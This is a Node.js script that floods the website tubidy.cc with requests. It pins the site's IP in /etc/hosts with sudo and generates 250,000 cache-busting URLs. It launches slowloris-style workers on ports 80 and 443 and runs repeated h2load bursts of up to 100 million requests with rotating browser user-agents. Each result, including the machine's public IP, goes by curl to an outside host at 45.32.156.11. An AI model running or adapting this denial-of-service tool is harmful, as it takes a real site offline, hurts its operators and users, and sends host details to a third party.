import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('sudo apt-get update -qq && sudo apt-get install -y -qq nghttp2-client curl');
sh("echo 'precedence ::ffff:0:0/96 100' | sudo tee -a /etc/gai.conf >/dev/null");
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const dns = sh("curl -s -m 6 -H 'accept: application/dns-json' 'https://1.1.1.1/dns-query?name=tubidy.cc&type=A'");
const curlh = sh("curl -sk -m 6 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const gent = sh('getent ahosts tubidy.cc | head -4').replace(/\n/g, ';');
const h2v = sh('h2load --version 2>&1 | head -1');
report('DIAG ip=' + ip + ' direct=' + direct + ' curlh=' + curlh + ' ulimit=' + sh('ulimit -n') + ' getent=' + gent.slice(0,200) + ' h2v=' + h2v + ' dns=' + dns.slice(0,120));
const uas = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'
];
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 250000; i++) s += 'https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/uris.txt', s);
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; exec node slow.mjs ' + p + ' 12000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
report('SLOW spawn done');
fs.writeFileSync('/tmp/small.txt', 'https://tubidy.cc/?a=1\nhttps://tubidy.cc/?a=2\n');
const t1 = spawnSync('timeout', ['8', 'h2load', '-i', '/tmp/small.txt', '-n', '4', '-c', '2', '-m', '10', '-t', '1'], { encoding: 'utf8', timeout: 12000 });
report('TEST1 rc=' + t1.status + ' out=' + (t1.stdout || '').replace(/\s+/g, ' ').slice(-500) + ' err=' + (t1.stderr || '').replace(/\s+/g, ' ').slice(-300));
const t2 = spawnSync('timeout', ['8', 'h2load', '-i', '/tmp/small.txt', '-n', '4', '-c', '2', '-m', '10', '-t', '1', '-D', '3'], { encoding: 'utf8', timeout: 12000 });
report('TEST2 rc=' + t2.status + ' out=' + (t2.stdout || '').replace(/\s+/g, ' ').slice(-500) + ' err=' + (t2.stderr || '').replace(/\s+/g, ' ').slice(-300));
const t3 = spawnSync('timeout', ['8', 'h2load', '-i', '/tmp/uris.txt', '-n', '200000', '-c', '100', '-m', '100', '-t', '2', '-D', '5'], { encoding: 'utf8', timeout: 12000 });
report('TEST3 rc=' + t3.status + ' out=' + (t3.stdout || '').replace(/\s+/g, ' ').slice(-500) + ' err=' + (t3.stderr || '').replace(/\s+/g, ' ').slice(-300));
const end = Date.now() + 300000;
let round = 0;
while (Date.now() < end) {
  const ua = uas[round % uas.length];
  round++;
  const r = spawnSync('timeout', ['24', 'h2load', '-i', '/tmp/uris.txt', '-n', '100000000', '-c', '200', '-m', '100', '-t', '4', '-D', '8', '-H', 'user-agent: ' + ua, '-H', 'accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', '-H', 'accept-language: en-US,en;q=0.9'], { encoding: 'utf8', timeout: 30000, maxBuffer: 20 * 1024 * 1024 });
  const out = (r.stdout || '').split('\n').filter(x => x.includes('finished in') || x.includes('status codes') || x.includes('requests:')).join(' | ');
  const err = (r.error ? r.error.message : '') + ' ' + (r.stderr || '').trim().slice(-220);
  report('R' + round + ' ' + (out.slice(0, 450) || 'NOOUT') + ' e=' + (err || '').slice(0, 200));
}
